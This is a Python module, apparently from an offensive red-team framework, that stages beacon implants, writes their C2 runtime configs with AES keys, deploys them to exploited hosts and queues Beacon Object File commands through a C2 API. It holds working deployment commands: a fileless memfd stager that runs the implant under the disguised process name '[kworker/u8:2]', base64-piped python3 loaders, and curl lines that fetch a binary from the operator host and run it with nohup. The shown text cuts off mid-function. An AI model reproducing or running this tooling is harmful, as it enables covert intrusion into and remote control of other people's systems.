"""BOF delivery through the lazyaddon beacon clients.

Beacon Object Files discovered in ``bofs/*.yaml`` travel to the target
exactly as their declaring lazyaddon client describes:

- ``beacon`` (Windows COFF BOFs): the ``bof:url`` command is queued for a
  connected Windows beacon; it downloads the object from the C2
  ``/bof/<name>`` endpoint (raw base64 object, the upstream wire format)
  and runs it through COFFLoader.
- ``blacksandbeacon`` (Linux ELF BOFs): the ``bof:url`` command is queued
  identically; the beacon downloads the position-independent ELF object
  and runs it through its ``RunELF`` loader with the datap argument API.

This module owns the client articulation: it reads the lazyaddon manifests
to compute install paths and staged binaries, stages BOF objects, builds
the delivery command, pushes it to the C2, deploys the client beacon on a
target reached through the atomic exploit bridge, and collects results
from the beacon history. CLI, loop and chains all call these functions.

Contracts:
    - ``BofDeliveryConfig``: paths, timeouts and HTTP knobs.
    - ``queue_to_beacon``: authenticated C2 push (single shared helper).
    - ``stage_bof`` / ``stage_client``: staging of BOF objects and the
      client beacon binary.
    - ``deploy_client``: deliver the beacon binary onto a target with a
      live atomic session and wait for the first check-in.
    - ``run_bof``: queue one BOF command and optionally wait for output.
    - ``recent_beacons``: snapshot of beacons seen by the C2.
"""

from __future__ import annotations

import base64
import json
import logging
import os
import re
import secrets
import shlex
import shutil
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import yaml

from core.network import is_unspecified_bind
from modules.beacon_config_builder import generate_bof_execution_command, sanitize_client_id
from modules.bof_registry import (
    BofMarketplace,
    stage_entry_bof,
)
from modules.c2_credentials import read_credentials

log = logging.getLogger("bof_delivery")

BASE_DIR = Path(__file__).resolve().parent.parent
ADDONS_DIR = BASE_DIR / "lazyaddons"
_CREDENTIALS_FILE = ".c2_credentials.txt"
_FALLBACK_OPERATOR = ("LazyOwn", "LazyOwn")
DEFAULT_SESSIONS_DIR = BASE_DIR / "sessions"
BOF_STAGING_SUBDIR = "temp_uploads/bofs"
BOF_URL_SEGMENT = "bof"
DEFAULT_TIMEOUT_S = 30.0
DEPLOY_WAIT_DEFAULT_S = 45.0
HTTP_TIMEOUT_S = 10.0
_POLL_INTERVAL_S = 1.0
_HANDOFF_PROBE_PREFIX = "__LZ_HANDOFF_"
_CLIENT_LOCAL_PATHS: dict[str, str] = {
    "blacksandbeacon": "temp_uploads/blacksandbeacon",
}
_CLIENT_CONFIG_NAMES: dict[str, str] = {
    "blacksandbeacon": "blacksandbeacon_config",
}
_CHECKOUT_CONFIG_RELPATHS: dict[str, tuple[str, ...]] = {
    "blacksandbeacon": ("build/config.json",),
}
_POLL_URI_SEGMENT = "/command/"
_DEFAULT_BEACON_CLIENT_ID = "linux_beacon"
_FILELESS_STAGER_SCRIPT = """import os,ssl,urllib.request,json
u=os.environ["BSB_STAGE_URL"].rstrip("/")
c=ssl._create_unverified_context()
g=lambda p:urllib.request.urlopen(urllib.request.Request(u+p),context=c).read()
e=g("/s/blacksandbeacon");n=g("/s/blacksandbeacon_config")
assert e[:4]==b"\\x7fELF";json.loads(n)
b=os.memfd_create("",0);os.write(b,e)
f=os.memfd_create("",0);os.write(f,n)
if os.environ.get("BSB_INPROCESS")!="1" and os.fork():os._exit(0)
os.setsid()
v=os.open("/dev/null",os.O_WRONLY)
os.dup2(v,0);os.dup2(v,1);os.dup2(v,2)
os.execve("/proc/self/fd/%d"%b,["[kworker/u8:2]"],dict(os.environ,BSB_CONFIG="/proc/self/fd/%d"%f))
"""
_FILELESS_STAGER_B64 = base64.b64encode(_FILELESS_STAGER_SCRIPT.encode()).decode()
_STAGE_PAYLOAD_RELPATH = "c2/stage_payload.py"


def _stage_payload_b64(external_root: str = "external/.exploit") -> str | None:
    """Return the upstream diskless stager as base64, when available.

    The upstream stager (``c2/stage_payload.py`` inside the
    blacksandbeacon checkout) speaks the token-gated ``/stage/`` contract,
    so the fallback chain prefers it whenever the checkout exists.

    Args:
        external_root: Checked-out beacon repositories root.

    Returns:
        Base64 of the stager script, or None when the checkout is absent.
    """
    path = Path(BASE_DIR) / external_root / "blacksandbeacon" / _STAGE_PAYLOAD_RELPATH
    try:
        source = path.read_bytes()
    except OSError:
        return None
    if b"BSB_STAGE_TOKEN" not in source:
        return None
    return base64.b64encode(source).decode()


_FILELESS_STAGE_TEMPLATES: list[str] = [
    # 1. Upstream diskless stager: token-gated /stage/ endpoints,
    #    AES-CFB + HMAC under HKDF(token), self-signed TLS accepted.
    "echo {stage_payload_b64} | base64 -d | "
    "BSB_STAGE_URL='https://{lhost}:{c2_port}' BSB_STAGE_TOKEN='{stage_token}' "
    "BSB_STAGE_INSECURE_TLS=1 python3 -",
    # 2. Raw /s/ channel: tokenless memfd loader over the implant-stage
    #    files (binary + runtime config staged by stage_client).
    "echo {stager_b64} | base64 -d | BSB_STAGE_URL='https://{lhost}:{c2_port}' python3 -",
    # 3. Last resort: disk-based bootstrap (visible, but works without
    #    python3-friendliness concerns beyond curl).
    "curl -sk https://{lhost}:{c2_port}/s/blacksandbeacon -o /tmp/.svc ; "
    "curl -sk https://{lhost}:{c2_port}/s/blacksandbeacon_config -o /tmp/config.json ; "
    "chmod 0755 /tmp/.svc && (nohup /tmp/.svc > /dev/null 2>&1 &)",
]
_DEPLOY_COMMANDS: dict[str, list[str]] = {
    "blacksandbeacon": _FILELESS_STAGE_TEMPLATES,
}
_DEPLOY_ATTEMPT_WAIT_S = 8.0


@dataclass
class BofDeliveryConfig:
    """Centralised knobs for the delivery service.

    Attributes:
        sessions_dir: Root of the default payload state.
        addons_dir: Lazyaddon manifest directory.
        external_root: Checked-out beacon repositories root.
        c2_host: Local C2 bind host for authenticated API calls.
        request_timeout: Wall-clock limit for one HTTP call.
        max_records: Cap for one result read.
    """

    sessions_dir: Path = field(default_factory=lambda: DEFAULT_SESSIONS_DIR)
    addons_dir: Path = field(default_factory=lambda: ADDONS_DIR)
    external_root: str = "external/.exploit"
    c2_host: str = "127.0.0.1"
    request_timeout: float = HTTP_TIMEOUT_S
    max_records: int = 50


@dataclass(frozen=True)
class ClientAddon:
    """One lazyaddon beacon client resolved from its YAML manifest.

    Attributes:
        name: addon name (``beacon`` or ``blacksandbeacon``).
        install_path: relative checkout path under ``external/.exploit``.
        repo_url: git repository.
        staged_binary: sessions-relative staged client binary path.
        os_family: target platform of the client.
    """

    name: str
    install_path: str
    repo_url: str
    staged_binary: str
    os_family: str


def load_client_addon(client: str, config: BofDeliveryConfig | None = None) -> ClientAddon:
    """Resolve one beacon client lazyaddon manifest.

    Args:
        client: Lazyaddon name (``beacon`` or ``blacksandbeacon``).
        config: Optional delivery configuration override.

    Returns:
        The resolved :class:`ClientAddon`.

    Raises:
        ValueError: Unknown client name or malformed manifest.
    """
    cfg = config or BofDeliveryConfig()
    name = (client or "").strip().lower()
    allowed = ("beacon", "blacksandbeacon", "blacksandbeacon_bof")
    if name not in allowed:
        raise ValueError(f"unknown BOF beacon client: {client!r} (expected: {', '.join(allowed)})")
    manifest_path = Path(cfg.addons_dir) / f"{name}.yaml"
    try:
        with open(manifest_path, "r", encoding="utf-8") as handle:
            data = yaml.safe_load(handle) or {}
    except Exception as exc:
        raise ValueError(f"client addon {name!r} unreadable: {exc}") from exc
    tool = data.get("tool") if isinstance(data, dict) else None
    if not isinstance(tool, dict):
        raise ValueError(f"client addon {name!r} has no tool section")
    install_path = str(tool.get("install_path", "") or "").strip()
    if not install_path or install_path.startswith("/") or ".." in Path(install_path).parts:
        raise ValueError(f"client addon {name!r} install_path unsafe: {install_path!r}")
    staged = _CLIENT_LOCAL_PATHS.get(name, "")
    os_family = str(data.get("os", "any")).strip().lower()
    return ClientAddon(
        name=name,
        install_path=install_path,
        repo_url=str(tool.get("repo_url", "") or "").strip(),
        staged_binary=staged,
        os_family=os_family,
    )


def staging_dir(config: BofDeliveryConfig | None = None) -> Path:
    """Return (and create) the BOF staging directory.

    Args:
        config: Optional delivery configuration override.

    Returns:
        The ``sessions/temp_uploads/bofs`` directory path.
    """
    cfg = config or BofDeliveryConfig()
    path = Path(cfg.sessions_dir) / BOF_STAGING_SUBDIR
    path.mkdir(parents=True, exist_ok=True)
    return path


def stage_bof(name: str, config: BofDeliveryConfig | None = None) -> str | None:
    """Stage one catalog BOF for delivery through its client.

    Args:
        name: Catalog BOF name (matches a ``bofs/*.yaml`` name).
        config: Optional delivery configuration override.

    Returns:
        The staged path, or None when nothing compiled is available.
    """
    cfg = config or BofDeliveryConfig()
    marketplace = BofMarketplace(sessions_dir=str(Path(cfg.sessions_dir)))
    try:
        entry = marketplace.catalog.get(name)
    except KeyError as exc:
        raise KeyError(str(exc)) from exc
    return stage_entry_bof(entry, sessions_dir=str(Path(cfg.sessions_dir)))


def beacon_runtime_config(
    client: str,
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Build the C2-aligned beacon runtime configuration.

    The configuration mirrors the lazyaddon example but rewires every
    endpoint onto the LazyOwn C2 contract: the poll URL becomes
    ``{c2.url}{uri}{client_id}`` on ``/command/``, the result report
    posts to the same ``/command/<client_id>`` route, and the AES key
    matches the C2's on-disk ``sessions/key.aes``. HMAC can stay enabled
    on the C2 only when the client signs requests; the packaged Linux
    client does not, so the operator payload must carry
    ``c2_require_beacon_hmac: false`` for this client.

    Args:
        client: Lazyaddon client name.
        client_id: Beacon client id the session will poll with.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        A config dict ready for ``json.dump`` next to the beacon binary.

    Raises:
        ValueError: Malformed client id or missing AES key.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    clean_id = sanitize_client_id(client_id)
    _scheme, c2_port, url = _beacon_transport(data)
    key_path = Path(cfg.sessions_dir) / "key.aes"
    if not key_path.is_file():
        raise ValueError(f"missing C2 AES key at {key_path} (boot the C2 once to generate it)")
    key_hex = key_path.read_bytes().hex()
    return {
        "c2": {
            "url": url,
            "uri": _POLL_URI_SEGMENT,
            "client_id": clean_id,
            "port": int(c2_port) if c2_port.isdigit() else 4444,
            "report_uri": f"{_POLL_URI_SEGMENT}{clean_id}",
            "log_dir": "sessions/logs",
            "upload_dir": "sessions/uploads",
        },
        "crypto": {
            "protocol": "lazybeacon/2",
            "master_key_hex": key_hex,
            "aes_key_hex": key_hex,
            "mode": "hybrid_pq",
            "replay_window_seconds": 300,
        },
        "timing": {
            "sleep_seconds": 6,
            "jitter_percent": 20,
            "curl_timeout_seconds": 10,
            "curl_connect_timeout_seconds": 5,
        },
        "network": {
            "user_agents": [
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/120.0",
                "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Firefox/120.0",
            ],
            "verify_tls": False,
        },
        # Desktop captures (bof desktop_vnc snap) stream base64 through
        # the captured output; 256 KiB keeps a half-scale RLE frame intact.
        "bof": {"download_chunk_size": 4096, "output_buffer_size": 262144},
        "backoff": {"base_seconds": 6, "max_seconds": 300},
    }


def write_client_config(
    client: str,
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> list[str]:
    """Write the generated runtime config into the addon checkout and staging dir.

    Args:
        client: Lazyaddon client name.
        client_id: Beacon client id.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        Paths written (checkout config plus the staged config copy).

    Raises:
        ValueError: Unknown client or missing checkout.
    """
    cfg = config or BofDeliveryConfig()
    addon = load_client_addon(client, cfg)
    config_names = _CLIENT_CONFIG_NAMES.get(addon.name)
    relpaths = _CHECKOUT_CONFIG_RELPATHS.get(addon.name)
    if not config_names or not relpaths:
        return []
    document = beacon_runtime_config(addon.name, client_id, cfg, payload)
    checkout = Path(BASE_DIR) / addon.install_path
    if not checkout.is_dir():
        raise ValueError(f"client checkout missing: {checkout}")
    written: list[str] = []
    for relpath in relpaths:
        target = checkout / relpath
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(json.dumps(document, indent=2), encoding="utf-8")
        written.append(str(target))
    staged = Path(cfg.sessions_dir) / "temp_uploads" / config_names
    staged.write_text(json.dumps(document, indent=2), encoding="utf-8")
    written.append(str(staged))
    return written


def stage_client(
    client: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Compile and stage a beacon client through its lazyaddon tool.

    Runs the addon ``tool.execute_command`` from the addon install path
    with the shared safe shell primitive, then rewrites the checkout
    runtime config to the LazyOwn C2 contract so the staged binary checks
    in with the operator's endpoints and key on first run.

    Args:
        client: Lazyaddon client name.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        The staged binary path (sessions-relative).

    Raises:
        ValueError: Unknown client or missing staged binary after the run.
    """
    from core.config import load_payload
    from core.safe_exec import safe_run_shell

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    addon = load_client_addon(client, cfg)
    checkout = Path(BASE_DIR) / addon.install_path
    if not checkout.is_dir():
        raise ValueError(f"client checkout missing: {checkout} (run the {addon.name} lazyaddon install first)")
    with open(Path(cfg.addons_dir) / f"{addon.name}.yaml", "r", encoding="utf-8") as handle:
        manifest = yaml.safe_load(handle) or {}
    tool = manifest.get("tool") or {}
    execute_command = str(tool.get("execute_command", "") or "").strip()
    if not execute_command:
        raise ValueError(f"client addon {addon.name!r} declares no execute_command")
    result = safe_run_shell(
        execute_command,
        allow=True,
        reason=f"stage BOF client {addon.name} for delivery",
        timeout=600,
        cwd=str(checkout),
    )
    if result.returncode != 0:
        log.warning("stage_client %s exited %s", addon.name, result.returncode)
    if result.stdout:
        log.info("stage_client %s: %s", addon.name, result.stdout[-400:])
    _build_portable_beacon(addon, cfg)
    client_id = str(data.get("beacon_client_id", "") or _DEFAULT_BEACON_CLIENT_ID).strip() or _DEFAULT_BEACON_CLIENT_ID
    try:
        write_client_config(addon.name, client_id, cfg, data)
    except ValueError as exc:
        if key_missing_from_error(exc):
            raise
        log.warning("client config not written: %s", exc)
    staged = _CLIENT_LOCAL_PATHS.get(addon.name)
    if staged is None:
        return ""
    staged_path = Path(cfg.sessions_dir) / staged
    if not staged_path.is_file():
        raise ValueError(f"no client binary staged for {addon.name!r}: expected {staged_path}")
    _raw_stage_for_implant_serving(addon.name, staged_path, cfg)
    return str(staged_path)


def _docker_container_for_ip(target: str) -> str:
    """Resolve the running container id that owns a docker IP.

    Args:
        target: IP address of a docker-networked lab host.

    Returns:
        Container name, or "" when the host is not a docker container.
    """
    if not target:
        return ""
    argv = [
        "docker",
        "ps",
        "--format",
        "{{.ID}}",
    ]
    try:
        from core.safe_exec import safe_run_argv

        listing = safe_run_argv(argv, timeout=20)
        if listing.returncode != 0:
            return ""
        for cid in (listing.stdout or "").split():
            probe = safe_run_argv(
                [
                    "docker",
                    "inspect",
                    "-f",
                    "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}",
                    cid,
                ],
                timeout=20,
            )
            if target in (probe.stdout or "").split():
                return cid.strip()
    except Exception as exc:
        log.debug("container lookup for %s failed: %s", target, exc)
    return ""


def _build_beacon_in_container(addon: ClientAddon, config: BofDeliveryConfig, target: str) -> bool:
    """Build the beacon inside the target container with its own toolchain.

    A binary built with the target's own compiler/loader runs on that
    userland unconditionally (old glibc, 32-bit distros). The source
    checkout is copied in, compiled with the same gcc recipe the Makefile
    uses, and the result is staged through the normal delivery path.

    Args:
        addon: Loaded client addon.
        config: Delivery configuration holding the sessions root.
        target: Victim address (docker container IP).

    Returns:
        True when the in-container binary was built and staged.
    """
    from core.safe_exec import safe_run_argv, safe_run_shell

    container = _docker_container_for_ip(target)
    if not container:
        return False
    checkout = (Path(BASE_DIR) / addon.install_path).resolve()
    if not checkout.is_dir():
        return False
    probe = safe_run_argv(["docker", "exec", container, "gcc", "-dumpversion"], timeout=30)
    if probe.returncode != 0:
        log.debug("in-container build skipped: no gcc in %s", container)
        return False
    tag = f"lz_bsb_src_{int(time.time())}"
    archive = checkout / "build" / f"{tag}.tgz"
    try:
        checkout.mkdir(parents=True, exist_ok=True)
        result = safe_run_shell(
            f"tar czf {shlex.quote(str(archive))} --exclude build --exclude .git .",
            allow=True,
            reason="pack beacon sources for in-container build",
            cwd=str(checkout),
            timeout=120,
        )
        if result.returncode != 0 or not archive.is_file():
            return False
        push = safe_run_argv(["docker", "cp", str(archive), f"{container}:/tmp/"], timeout=60)
        if push.returncode != 0:
            return False
        build_cmd = (
            "mkdir -p /tmp/bsb && cd /tmp/bsb && tar xzf /tmp/{tag}.tgz && "
            "mkdir -p build && "
            "gcc -std=gnu99 -Wall -O2 -I include -I beacons/v1 "
            "-o build/beacon beacons/v1/beacon.c include/config.c include/aes.c "
            "include/aes_cfb.c include/cJSON.c include/beacon_common.c "
            "-rdynamic -lcurl -lssl -lcrypto"
        ).format(tag=tag)
        build = safe_run_argv(
            ["docker", "exec", container, "sh", "-c", build_cmd],
            timeout=600,
        )
        if build.returncode != 0:
            log.debug("in-container beacon build failed: %s", (build.stderr or "")[-300:])
            return False
        pull = safe_run_argv(
            ["docker", "cp", f"{container}:/tmp/bsb/build/beacon", str(checkout / "build" / "beacon")],
            timeout=60,
        )
        if pull.returncode != 0:
            return False
    finally:
        try:
            archive.unlink(missing_ok=True)
        except OSError:
            pass
    staged_path = Path(config.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name]
    try:
        shutil.copy2(checkout / "build" / "beacon", staged_path)
    except OSError as exc:
        log.warning("in-container beacon staged copy failed: %s", exc)
        return False
    log.info("%s beacon built inside %s and staged (%s)", addon.name, container, staged_path)
    return True


def _build_portable_beacon(addon: ClientAddon, config: BofDeliveryConfig) -> bool:
    """Build the beacon as a static musl binary when docker is available.

    Host toolchains link the beacon against the operator glibc; old
    targets (Metasploitable 2, glibc 2.7) cannot run those binaries. A
    static musl build inside an alpine container runs on any Linux
    userland. Falls back silently to whatever the addon/host toolchain
    already produced.

    Args:
        addon: Loaded client addon.
        config: Delivery configuration holding the sessions root.

    Returns:
        True when the portable binary was built and staged.
    """
    from core.safe_exec import safe_run_shell

    checkout = (Path(BASE_DIR) / addon.install_path).resolve()
    if not checkout.is_dir():
        return False
    checkout_quoted = shlex.quote(str(checkout))
    result = safe_run_shell(
        f"docker run --rm -v {checkout_quoted}:/src -w /src alpine:latest sh -c "
        f"'apk add --no-cache build-base curl-dev openssl-dev >/dev/null 2>&1 && "
        f'make beacon LDFLAGS="-static -lcurl -lssl -lcrypto" >/dev/null 2>&1 && '
        f"strip build/beacon'",
        allow=True,
        reason=f"build static {addon.name} beacon for old-glibc targets",
        timeout=900,
    )
    if result.returncode != 0:
        log.debug("portable beacon build skipped: %s", (result.stderr or "")[-200:])
        return False
    staged_path = Path(config.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name]
    try:
        shutil.copy2(checkout / "build" / "beacon", staged_path)
    except OSError as exc:
        log.warning("portable beacon staged copy failed: %s", exc)
        return False
    log.info("portable %s beacon built and staged (%s)", addon.name, staged_path)
    return True


def _raw_stage_for_implant_serving(addon_name: str, binary_path: Path, config: BofDeliveryConfig) -> None:
    """Copy the staged client into ``sessions/`` so ``/s/<name>`` serves it.

    The raw ``/s/`` route serves only the fixed implant-stage file names;
    it is the bootstrap channel the beacon itself downloads its binary
    and runtime config from before the encrypted beacon protocol works.

    Args:
        addon_name: Client addon name.
        binary_path: Staged binary path under ``sessions/temp_uploads/``.
        config: Delivery configuration holding the sessions root.
    """
    config_name = _CLIENT_CONFIG_NAMES.get(addon_name)
    if not config_name:
        return
    try:
        shutil.copy2(binary_path, Path(config.sessions_dir) / addon_name)
        config_file = Path(config.sessions_dir) / "temp_uploads" / config_name
        if config_file.is_file():
            shutil.copy2(config_file, Path(config.sessions_dir) / config_name)
    except OSError as exc:
        log.warning("raw stage copy failed: %s", exc)


def _bool_flag(value: Any) -> bool:
    """Return True for the payload boolean spellings."""
    if isinstance(value, bool):
        return value
    return str(value or "").strip().lower() in ("1", "true", "yes", "on")


def _beacon_transport(data: dict[str, Any]) -> tuple[str, str, str]:
    """Resolve the beacon channel scheme, port and base URL.

    Old guests (Metasploitable 2) cannot negotiate modern TLS, but the C2
    also exposes the same Flask app on ``http_port``. ``beacon_http_transport``
    opts a lab into that plaintext bootstrap channel; operator API calls
    keep using the HTTPS listener.

    Args:
        data: Live payload mapping.

    Returns:
        ``(scheme, port, base_url)`` where ``port`` is a string.
    """
    host = str(data.get("c2_bind_address", "") or "").strip()
    if is_unspecified_bind(host):
        host = str(data.get("lhost", "127.0.0.1") or "127.0.0.1")
    if _bool_flag(data.get("beacon_http_transport")):
        port = str(data.get("http_port", "8080") or "8080")
        return "http", port, f"http://{host}:{port}"
    port = str(data.get("c2_port", "4444") or "4444")
    return "https", port, f"https://{host}:{port}"


def key_missing_from_error(exc: Exception) -> bool:
    """Return True when the error text points at a missing AES key.

    Args:
        exc: The caught exception.

    Returns:
        True when the stage flow must stop (key absence is fatal, config
        write failures for other reasons only degrade to a warning).
    """
    text = str(exc)
    return "key.aes" in text


def delivery_command(
    bof_name: str,
    c2_url: str,
    args: list[str] | None = None,
    bofs_dir: str = BOF_URL_SEGMENT,
) -> str:
    """Build the ``bof:`` delivery command for one BOF.

    Args:
        bof_name: Catalog BOF name.
        c2_url: C2 base URL (``https://<lhost>:<c2_port>``).
        args: Optional argument list joined with commas.
        bofs_dir: URL segment serving the staged BOFs.

    Returns:
        The command string.

    Raises:
        ValueError: Invalid tokens (see beacon_config_builder).

    Raises:
        ValueError: When any token breaks the ``bof:`` contract.
    """
    return generate_bof_execution_command(bof_name, c2_url, args=args, bofs_dir=bofs_dir)


def _c2_channel_base(cfg: BofDeliveryConfig, payload: dict[str, Any]) -> str:
    """Return the base URL of the C2 channel for operator-side API calls.

    The C2 binds ``c2_bind_address`` (else ``lhost``), so operator-side
    queueing must target the same address the beacons poll: the payload
    lhost, falling back to the configured loopback host when lhost is a
    wildcard or missing.

    Args:
        cfg: Delivery configuration holding the fallback host.
        payload: Payload mapping with lhost and c2_port.

    Returns:
        A base URL without a trailing slash.
    """
    host = str(payload.get("c2_bind_address", "") or "").strip()
    if is_unspecified_bind(host):
        host = str(payload.get("lhost", "") or "").strip()
    if is_unspecified_bind(host):
        host = cfg.c2_host
    port = str(payload.get("c2_port", "4444"))
    return f"https://{host}:{port}"


def operator_auth_pairs(
    payload: dict[str, Any],
    config: BofDeliveryConfig | None = None,
) -> list[tuple[str, str]]:
    """Return the operator credential pairs in authentication try order.

    ``.c2_credentials.txt`` is the only live source: when it holds a
    complete pair, it is the sole candidate. Payload credentials are
    used only before the first C2 boot has created the file, so a
    rotation can never leave a stale password in a second store.

    Args:
        payload: Payload mapping override.
        config: Optional delivery configuration holding the sessions root.

    Returns:
        Ordered unique ``(user, password)`` pairs (never empty).
    """
    cfg = config or BofDeliveryConfig()
    credentials_file = Path(cfg.sessions_dir).parent / _CREDENTIALS_FILE
    user, password = read_credentials(credentials_file)
    if user and password:
        return [(user, password)]
    user = str(payload.get("c2_user", "") or "").strip()
    password = str(payload.get("c2_pass", "") or "").strip()
    if user and password:
        return [(user, password)]
    return [_FALLBACK_OPERATOR]


def _c2_ssl_context() -> ssl.SSLContext:
    """Return the pinned, legacy-suite-tolerant TLS context for C2 calls.

    The masquerade shield deliberately serves an outdated cipher suite
    (``ECDHE-RSA-AES256-SHA``), which OpenSSL 3 rejects at the default
    security level, so the handshake needs ``SECLEVEL=1``. The weakened
    suite is not trusted blindly: when the listener certificate is
    available locally (``cert.pem``, the same file the C2 serves) it is
    the only trusted CA, so a network impostor cannot answer even with a
    downgraded handshake. Without the certificate the context degrades
    to the unverified lab default.
    """
    context = ssl.create_default_context()
    context.check_hostname = False
    cert_file = Path(BASE_DIR) / "cert.pem"
    context.verify_mode = ssl.CERT_NONE
    if cert_file.is_file():
        try:
            context.load_verify_locations(cafile=str(cert_file))
            context.verify_mode = ssl.CERT_REQUIRED
        except (ssl.SSLError, OSError):
            context.verify_mode = ssl.CERT_NONE
    try:
        context.minimum_version = ssl.TLSVersion.TLSv1_2
        context.set_ciphers("DEFAULT@SECLEVEL=1")
    except (ssl.SSLError, ValueError, AttributeError):
        pass
    return context


def _authed_c2_call(
    url: str,
    method: str,
    body: bytes | None,
    headers: dict[str, str],
    pairs: list[tuple[str, str]],
    timeout: float,
) -> urllib.request.Request | None:
    """Perform one authenticated C2 call, retrying credential pairs on 401.

    Args:
        url: Absolute C2 URL.
        method: HTTP method.
        body: Pre-encoded request body (None for GET).
        headers: Request headers (Authorization is filled per pair).
        pairs: Credential pairs from :func:`operator_auth_pairs`.
        timeout: Request timeout seconds.

    Returns:
        The last :class:`urllib.request.Request` used when every pair
        answered 401 (caller decides), None on transport failure.
    """
    context = _c2_ssl_context()
    for user, password in pairs:
        request = urllib.request.Request(
            url,
            data=body,
            method=method,
            headers={
                **headers,
                "Authorization": f"Basic {base64.b64encode(f'{user}:{password}'.encode()).decode()}",
            },
        )
        try:
            with urllib.request.urlopen(request, timeout=timeout, context=context) as response:  # nosec B310 - validated C2 URL
                response.read()
                return request
        except urllib.error.HTTPError as exc:
            if exc.code != 401:
                raise
            log.debug("C2 rejected %s with 401 for operator %s", url, user)
        except Exception:
            raise
    return None


def queue_to_beacon(
    client_id: str,
    command: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> bool:
    """Queue one command for a connected beacon through the C2 API.

    Posts the form to ``https://<lhost>:<c2_port>/issue_command`` with
    Basic auth taken from the payload configuration. Self-signed
    certificates are accepted because the C2 channel is already
    end-to-end encrypted by the beacon protocol itself.

    Args:
        client_id: Beacon client id (validated).
        command: Full command string (e.g. ``bof:https://...``).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        True when the C2 accepted the command.

    Raises:
        ValueError: Malformed client id.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    clean_id = sanitize_client_id(client_id)
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/issue_command"
    form = urllib.parse.urlencode({"client_id": clean_id, "command": command}).encode()
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        request = _authed_c2_call(
            url,
            "POST",
            form,
            headers,
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
    except Exception as exc:
        log.error("failed to reach C2 at %s: %s", url, exc)
        return False
    if request is None:
        log.error(
            "C2 rejected every operator credential pair for %s — restart the C2 "
            "(python3 lazyc2.py or c2_server start) so it accepts the payload.json pair",
            url,
        )
        return False
    log.info("queued %s for beacon %s", command[:60], clean_id)
    return True


def recent_beacons(
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    live_only: bool = False,
) -> list[dict[str, Any]]:
    """Return the beacons currently seen by the C2.

    Queries the authenticated ``/api/dashboard`` endpoint; falls back to
    the on-disk beacon history files when the C2 is not reachable. With
    ``live_only`` the disk fallback is skipped so a stale sessions
    directory can never fake a connected beacon — the honest answer for
    liveness decisions, since a dead container leaves fresh-looking
    history behind.

    Args:
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        live_only: Skip the disk-history fallback.

    Returns:
        A list of ``{client_id, hostname, user, last_seen}`` dicts.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/dashboard"
    try:
        request = _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        if request is not None:
            with urllib.request.urlopen(request, timeout=cfg.request_timeout, context=_c2_ssl_context()) as response:  # nosec B310 - validated C2 URL
                body = json.loads(response.read().decode("utf-8", "replace"))
            beacons = body.get("active_beacons") or []
            if isinstance(beacons, list):
                return [item if isinstance(item, dict) else {"client_id": str(item)} for item in beacons]
    except Exception as exc:
        log.debug("dashboard query failed: %s", exc)
    if live_only:
        return []
    return _beacons_from_history(cfg)


def connected_clients(
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> set[str]:
    """Return beacon ids the C2 currently has checked in.

    Uses the C2 dashboard payload's ``connected_clients`` set, which is
    updated on the beacon poll GET before any command result exists. This
    is the canonical check-in signal for a freshly launched implant that
    has not reported a command result yet.

    Args:
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        Sanitized client ids currently connected to the C2; empty when the
        endpoint is unreachable or unauthenticated.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/dashboard"
    try:
        request = _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        if request is None:
            return set()
        with urllib.request.urlopen(request, timeout=cfg.request_timeout, context=_c2_ssl_context()) as response:  # nosec B310 - validated C2 URL
            body = json.loads(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        log.debug("connected-clients query failed at %s: %s", url, exc)
        return set()
    rows = body.get("connected_clients") or []
    clients: set[str] = set()
    for row in rows:
        try:
            clients.add(sanitize_client_id(str(row)))
        except ValueError:
            continue
    return clients


def beacon_connected(
    client_id: str,
    config: BofDeliveryConfig | None = None,
